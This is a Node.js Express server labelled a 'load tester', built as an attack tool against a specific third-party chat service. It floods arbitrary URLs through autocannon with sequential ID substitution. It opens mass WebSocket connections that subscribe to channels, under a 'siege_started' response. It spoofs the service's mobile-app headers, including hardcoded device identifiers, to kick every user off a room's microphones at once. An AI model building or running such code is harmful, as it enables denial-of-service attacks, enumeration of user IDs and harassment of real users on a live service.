const express = require('express');
const autocannon = require('autocannon');
const WebSocket = require('ws');
const axios = require('axios');
const cors = require('cors');
const app = express();
const port = process.env.PORT || 3000;

app.use(cors());
app.use(express.json({ limit: '50mb' }));
app.use(express.static('.'));

// Universal Headers Helper
const getBaseHeaders = (token) => ({
    "Authorization": `Bearer ${token}`,
    "Accept": "application/json",
    "Content-Type": "application/json",
    "User-Agent": "Dart/3.11 (dart:io)",
    "x-app-version": "14",
    "x-app-code": Date.now().toString(),
    "x-localization": "ar",
    "newversiondevice": "c4378a67cddae0545e3704c917f46257f2c6dd3b30de6dc28602c82953de1f32",
    "unique-id": "flkBZa3GQeico3OUV8zrKM"
});

app.post('/api/test', (req, res) => {
    const { url, method, headers, body, connections, duration, sequencer } = req.body;
    let requests = [];
    if (sequencer && sequencer.enabled) {
        let currentSeq = parseInt(sequencer.start) || 0;
        const step = parseInt(sequencer.step) || 1;
        const varName = sequencer.variable || 'id';
        const placeholder = `{{${varName}}}`;
        const count = 1000;
        const bodyStr = body ? JSON.stringify(body) : null;
        const headStr = JSON.stringify(headers);
        for (let i = 0; i < count; i++) {
            const val = currentSeq;
            currentSeq += step;
            const finalHeaders = JSON.parse(headStr.replace(new RegExp(placeholder, 'g'), val));
            const finalBody = bodyStr ? bodyStr.replace(new RegExp(placeholder, 'g'), val) : undefined;
            const finalUrl = url.replace(new RegExp(placeholder, 'g'), val);
            requests.push({ method: method || 'POST', headers: finalHeaders, body: finalBody, path: new URL(finalUrl).pathname + new URL(finalUrl).search });
        }
    } else {
        requests.push({ method: method || 'POST', headers: headers || {}, body: body ? JSON.stringify(body) : undefined, path: new URL(url).pathname + new URL(url).search });
    }
    const instance = autocannon({ url: new URL(url).origin, connections: connections || 10, duration: duration || 10, requests: requests }, (err, result) => {
        if (err) return res.status(500).json({ error: err.message });
        res.json(result);
    });
    autocannon.track(instance, { render: false });
});

app.post('/api/socket-test', (req, res) => {
    const { url, count, channels, duration } = req.body;
    let activeSockets = [];
    for (let i = 0; i < count; i++) {
        const ws = new WebSocket(url);
        ws.on('open', () => {
            if (channels) channels.forEach(ch => {
                ws.send(JSON.stringify({ event: "pusher:subscribe", data: { channel: ch.replace('{{id}}', i) } }));
            });
        });
        activeSockets.push(ws);
    }
    setTimeout(() => { activeSockets.forEach(s => s.close()); activeSockets = []; }, duration * 1000);
    res.json({ status: "siege_started" });
});

app.post('/api/room-sweep', async (req, res) => {
    const { roomId, token } = req.body;
    try {
        const headers = getBaseHeaders(token);
        
        // 1. Get Room Info
        const roomRes = await axios.post('https://sh8afchat.com/api/rooms/enter_room', 
            { room_pass: "", owner_id: roomId },
            { headers }
        );

        const mics = roomRes.data.data.microphones;
        const targets = mics.filter(m => m !== 'empty' && m.id).map(m => m.id);

        if (targets.length === 0) return res.json({ status: "success", message: "No users found on microphones.", kicked: 0 });

        // 2. Clear them all
        const results = await Promise.allSettled(targets.map(userId => 
            axios.post('https://sh8afchat.com/api/rooms/leave-microphone', 
                { owner_id: roomId, user_id: userId },
                { headers }
            )
        ));

        const successCount = results.filter(r => r.status === 'fulfilled').length;
        res.json({ status: "success", message: `Swept ${successCount} users from stage.` });
    } catch (error) {
        console.error("Sweep Failed:", error.response ? error.response.status : error.message);
        res.status(error.response ? error.response.status : 500).json({ 
            error: error.message, 
            status: error.response ? error.response.status : 500,
            details: error.response ? error.response.data : null 
        });
    }
});

app.listen(port, () => {
    console.log(`Load Tester Server running at http://localhost:${port}`);
});
